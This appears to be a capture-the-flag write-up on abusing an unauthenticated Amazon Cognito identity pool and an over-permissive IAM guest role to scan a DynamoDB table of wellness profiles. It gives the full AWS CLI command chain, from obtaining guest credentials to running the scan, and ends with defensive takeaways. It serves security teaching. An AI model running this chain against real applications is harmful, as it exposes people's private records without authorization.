# Day 03 — Complimentary

- **Domain:** Cloud Security (AWS)
- **Target:** *Byte Lotus Wellness* web application (Amazon Cognito + DynamoDB)
- **Objective:** Abuse an unauthenticated Amazon Cognito Identity Pool and an overly permissive IAM role to query backend DynamoDB data directly.

---

## Core Concepts

- **Amazon Cognito Unauthenticated Identity Pools:** Allow guest users to obtain temporary AWS STS credentials (`AccessKeyId`, `SecretAccessKey`, `SessionToken`) without logging in.
- **Over-Permissive IAM Policies:** Granting `dynamodb:Scan` or broad `dynamodb:*` permissions to the unauthenticated guest role lets anyone bypass the frontend UI and read every item in the table.
- **Client-Side Configuration Exposure:** Frontend JavaScript (`app.js`) necessarily contains the Cognito Identity Pool ID and table/resource identifiers, so security must live in IAM policies, not obscurity.

---

## Attack Flow

```mermaid
flowchart LR
    JS["Frontend app.js\n(IdentityPoolId + Table)"] --> ID["cognito-identity get-id"]
    ID --> CREDS["get-credentials-for-identity\n(Temporary STS Keys)"]
    CREDS --> DDB["aws dynamodb scan\n(Over-Permissive Guest Role)"]
```

## Methodology & Workflow

1. **Frontend Inspection:**
   - Inspect `app.js` / browser DevTools Network & Sources tabs to locate:
     - AWS Region (e.g., `us-east-1`)
     - Cognito `IdentityPoolId`
     - DynamoDB table name (e.g., `complimentary-GuestWellnessProfiles`)
2. **Obtain an Unauthenticated Identity ID:**
   ```bash
   aws cognito-identity get-id \
     --identity-pool-id "<IDENTITY_POOL_ID>" \
     --region us-east-1
   ```
3. **Exchange Identity ID for Temporary AWS Credentials:**
   ```bash
   aws cognito-identity get-credentials-for-identity \
     --identity-id "<IDENTITY_ID>" \
     --region us-east-1
   ```
4. **Export Temporary Credentials & Query DynamoDB:**
   ```bash
   export AWS_ACCESS_KEY_ID="<AccessKeyId>"
   export AWS_SECRET_ACCESS_KEY="<SecretKey>"
   export AWS_SESSION_TOKEN="<SessionToken>"

   aws dynamodb scan \
     --table-name "complimentary-GuestWellnessProfiles" \
     --region us-east-1
   ```
5. **Analyze Output:**
   - Review returned guest profile records for sensitive entries and the challenge flag.

---

## Defensive Takeaways

- Disable unauthenticated identities in Cognito unless strictly required.
- Apply least-privilege IAM policies: restrict `dynamodb:GetItem` / `Query` using leading-key conditions (`dynamodb:LeadingKeys` tied to `${cognito-identity.amazonaws.com:sub}`) and never grant `dynamodb:Scan` to guest roles.

---

[← Back to Index](../README.md)
